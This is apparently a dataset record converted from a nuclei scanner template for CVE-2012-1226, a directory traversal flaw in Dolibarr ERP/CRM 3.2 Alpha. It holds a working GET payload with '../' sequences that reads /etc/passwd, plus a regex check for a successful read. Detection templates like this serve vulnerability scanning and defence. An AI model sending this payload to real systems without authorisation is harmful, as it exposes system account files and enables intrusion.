# Slot: 6a6aa278dadd0acf
## Domain
security/nuclei/high

## Invariant
Dolibarr ERP/CRM 3.2 Alpha - Multiple Directory Traversal Vulnerabilities

## Context
tags: cve, cve2012, lfi, dolibarr, traversal, edb, vuln
cwe: CWE-22
provenance: nuclei-templates/http/cves/2012/CVE-2012-1226.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/document.php?modulepart=project&file=../../../../../../../etc/passwd']

## Gate
- regex part=body values=['root:.*:0:0:'] cond=or
- status part=body values=[200] cond=or

## Embedding
9Nz+AgHl/AX3CBjwBfoKBfMSCBAO/yHs9xr39e7EAAP8+RD/5gkC+AMI9fvw7PD8APcG/QH+/vYIEPYHEgjPCAgL+PTxD/sABw8ICfz8/wX7A/v3CgYCEh37B/kaDPAAF/jwf/P/AgID/AX4/vkW8STmAvYC+vMP+QEaDgQGECEHA/8E9gMECvT/BPr3/AL0/g30BvTsBw3+/+4EDgTwCPf0/S3v4g0T+fcB/wT39/jpCgAV+wj5E/sE6f0G/ur4BfAMBgwD+wMwEf4O4P/06PgB/wYI/PYD+Q0KAwUH+Jj09/3w+wgF7f4KD/Px+gsB+/Eb8f/47wn+JgH7+gcaGesM7QACEwr9EPznBf//9A4KCw4DFgrs/g356hL/C/cP+QL7DfH9Ie32AxHrAPH9/AQA8AL7+AYPDAHs8f4Q+6zsEvr1DwLr7/QBC/3vDRAg//v5/g83CPsOAhUBB/H6EvQKFAb//fYECvv/BugLBQ38CADq/xER+/3j8R37EQj7

## Metadata
- source: marked
- severity: high
